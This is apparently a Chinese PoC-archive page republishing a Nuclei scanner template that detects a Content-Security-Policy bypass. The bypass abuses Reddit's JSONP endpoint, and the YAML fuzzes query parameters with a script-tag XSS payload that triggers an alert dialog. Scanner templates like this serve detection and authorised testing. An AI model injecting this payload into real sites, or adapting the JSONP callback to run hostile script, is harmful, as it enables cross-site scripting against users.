---
title: 'reddit-api-csp-bypass: Content-Security-Policy Bypass - Reddit API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Reddit API CSP Bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/reddit-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/AeQusdClbKIGShdiLeLPfeDmiLLg58TGg8zTtWtIG5eMXWo4lKG1JK7PZVawxV2Rnktkx-2HKptFtQD-mF7bX5kCBfyCroIPuBcXyIHpKaEQFaii
references:
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/renniepak/CSPBypass
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://securinglaravel.com/security-tip-bypassing-content-security-policy-with-base/
---

# reddit-api-csp-bypass: Content-Security-Policy Bypass - Reddit API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AeQusdClbKIGShdiLeLPfeDmiLLg58TGg8zTtWtIG5eMXWo4lKG1JK7PZVawxV2Rnktkx-2HKptFtQD-mF7bX5kCBfyCroIPuBcXyIHpKaEQFaii) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Reddit API CSP Bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: reddit-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Reddit API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,reddit-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "reddit.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: reddit_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.reddit.com/.json?limit=1&jsonp=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "reddit_api_csp_xss == true"
# digest: 4b0a00483046022100809833e6294d4fca56bf823a1a0c410b7ef7f2927dc5be45cacadf7e8cab12ce022100b8bb6976f0c3e373af7c2440d5c61beac64bd260c90cc8813002d22fbe6a0131:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_reddit-api-csp-bypass-content-security-policy-bypass-reddit-api.yaml`](../../pocs/2025/2025_reddit-api-csp-bypass-content-security-policy-bypass-reddit-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/reddit-api-csp-bypass.yaml
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://github.com/renniepak/CSPBypass
- https://blog.voorivex.team/a-weird-csp-bypass-led-to-35k-bounty
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://infosecwriteups.com/riding-the-waves-of-api-versioning-unmasking-a-stored-xss-vulnerability-bypassing-csp-using-c039c10df2b1
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://securinglaravel.com/security-tip-bypassing-content-security-policy-with-base/
